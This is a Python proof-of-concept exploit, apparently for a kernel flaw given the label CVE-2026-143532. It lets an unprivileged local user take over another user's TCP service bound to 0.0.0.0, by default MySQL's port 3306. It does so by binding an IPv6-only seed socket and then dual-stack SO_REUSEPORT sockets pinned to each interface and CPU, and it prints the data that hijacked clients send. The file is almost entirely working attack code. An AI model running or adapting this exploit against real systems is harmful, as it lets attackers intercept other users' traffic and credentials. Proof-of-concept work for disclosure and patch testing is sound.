#!/usr/bin/env python3
# SPDX-License-Identifier: MIT
# Copyright (c) 2026 Juan Agustin Niccolini <juanagusnicco@gmail.com>
#
# CVE-2026-143532 proof of concept: take over another user's TCP service
# listening on 0.0.0.0 and print what its clients send.
#
# Set TARGET_PORT to the port of the service to take over, then:
#
#   python3 poc.py
#
# Needs no privileges. The service keeps running and is never restarted.
import errno, os, select, socket, sys

TARGET_PORT = 3306

SO_INCOMING_CPU = 49

# 1. Bind a socket that does not conflict with the victim: IPv6-only,
#    so it shares no address with a service on 0.0.0.0. The kernel
#    checks it, admits it, and remembers it as the port's cached socket.
seed = socket.socket(socket.AF_INET6, socket.SOCK_STREAM)
seed.setsockopt(socket.IPPROTO_IPV6, socket.IPV6_V6ONLY, 1)
seed.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEPORT, 1)
try:
    seed.bind(("::", TARGET_PORT))
except OSError as e:
    if e.errno == errno.EACCES:
        sys.exit(f"port {TARGET_PORT} is a privileged port, which this "
                 f"does not reach")
    sys.exit(f"the seed bind was refused ({e.strerror}): the service on "
             f"port {TARGET_PORT} listens on IPv6 as well, so it does not "
             f"have the shape this attack needs")

# 2. Sockets that do conflict: dual-stack, so they cover the victim's
#    0.0.0.0. The kernel admits them without any check because they resemble
#    the seed. One per interface and CPU: being bound to the interface a
#    connection arrives on, and to the CPU that handles it, makes them a
#    better match for it than the victim's socket.
listeners = []
for _, ifname in socket.if_nameindex():
    for cpu in range(os.cpu_count()):
        s = socket.socket(socket.AF_INET6, socket.SOCK_STREAM)
        s.setsockopt(socket.IPPROTO_IPV6, socket.IPV6_V6ONLY, 0)
        s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEPORT, 1)
        s.setsockopt(socket.SOL_SOCKET, socket.SO_BINDTODEVICE,
                     ifname.encode())
        s.setsockopt(socket.SOL_SOCKET, SO_INCOMING_CPU, cpu)
        try:
            s.bind(("::", TARGET_PORT))
            s.listen(128)
        except OSError as e:
            sys.exit(f"bind refused ({e.strerror}): this kernel is fixed")
        listeners.append(s)
print(f"listening on port {TARGET_PORT} as uid {os.getuid()} with "
      f"{len(listeners)} sockets", flush=True)

# 3. Print the hijacked traffic.
while True:
    for s in select.select(listeners, [], [])[0]:
        conn, peer = s.accept()
        conn.settimeout(2)
        try:
            data = conn.recv(4096)
        except OSError:
            data = b""
        print(f"from {peer[0]}:{peer[1]}: {data!r}", flush=True)
        conn.close()
